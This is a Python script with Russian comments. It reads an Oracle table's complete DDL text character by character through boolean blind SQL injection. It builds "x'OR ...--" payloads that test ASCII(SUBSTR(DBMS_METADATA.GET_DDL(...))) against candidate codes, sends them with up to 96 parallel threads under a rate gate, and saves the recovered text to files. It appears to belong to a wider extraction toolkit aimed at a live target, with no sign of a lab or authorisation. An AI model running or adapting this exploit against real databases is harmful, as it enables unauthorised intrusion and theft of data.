"""Полный текст DDL таблицы — позиция за позицией.

Построчное чтение пар кавычек обрывается на пробеле и переводе строки, а
нужен точный текст: в DDL есть комментарии к колонкам, которые и объясняют
смысл полей. Текст читается подряд, символ за символом, одним кодом на
позицию; неопознанный символ помечается как «?».

    python3 tab_ddl_text.py REESTRFL_RN 600
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from src_row import truth  # noqa: E402

inventory.GATE.rate = 400.0

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100

CODES = ([32] + list(range(65, 91)) + list(range(48, 58)) + [9, 10, 44, 46, 40,
         41, 45, 95, 34, 59, 61, 35, 36, 37, 38, 39, 42, 43, 47, 58, 62, 63, 64,
         91, 92, 93, 94, 96, 123, 124, 125, 126] + list(range(97, 123)))


def payload(cond):
    return PREFIX + cond + SUFFIX


def ddl_inner(table):
    return "(SELECT DBMS_METADATA.GET_DDL('TABLE','%s') FROM DUAL)" % table


def char_at(inner, pos):
    for code in CODES:
        cond = 'ASCII(SUBSTR(%s,%d)) = %d' % (inner, pos, code)
        if len(payload(cond)) > LIMIT:
            return pos, None
        inventory.GATE.wait()
        try:
            if truth(cond, attempts=1, timeout=8):
                return pos, code
        except Exception:  # noqa: BLE001
            continue
    return pos, None


def main():
    table = sys.argv[1]
    maxpos = int(sys.argv[2]) if len(sys.argv) > 2 else 600
    workers = int(sys.argv[3]) if len(sys.argv) > 3 else 96
    inner = ddl_inner(table)

    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..',
                        'data', 'grp', 'tab_ddl_text.txt')
    json_path = os.path.join(os.path.dirname(path), 'tab_ddl_text.json')
    os.makedirs(os.path.dirname(path), exist_ok=True)

    chars = {}

    def save():
        text = ''.join(chr(chars[p]) if chars.get(p) is not None else '?'
                       for p in range(1, maxpos + 1))
        with open(path, 'w', encoding='utf-8') as fh:
            fh.write(text)
        out = {
            'table': table,
            'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
            'read': len(chars),
            'text': text,
        }
        with open(json_path, 'w', encoding='utf-8') as fh:
            json.dump(out, fh, ensure_ascii=False, indent=1)

    with ThreadPoolExecutor(max_workers=workers) as pool:
        for pos, code in pool.map(lambda p: char_at(inner, p), range(1, maxpos + 1)):
            chars[pos] = code
            if pos % 20 == 0:
                save()
                print('прочитано %d позиций' % pos, flush=True)

    save()
    text = ''.join(chr(chars[p]) if chars.get(p) is not None else '?'
                   for p in range(1, maxpos + 1))
    print(repr(text), flush=True)
    print('записано: %s' % path)


if __name__ == '__main__':
    main()
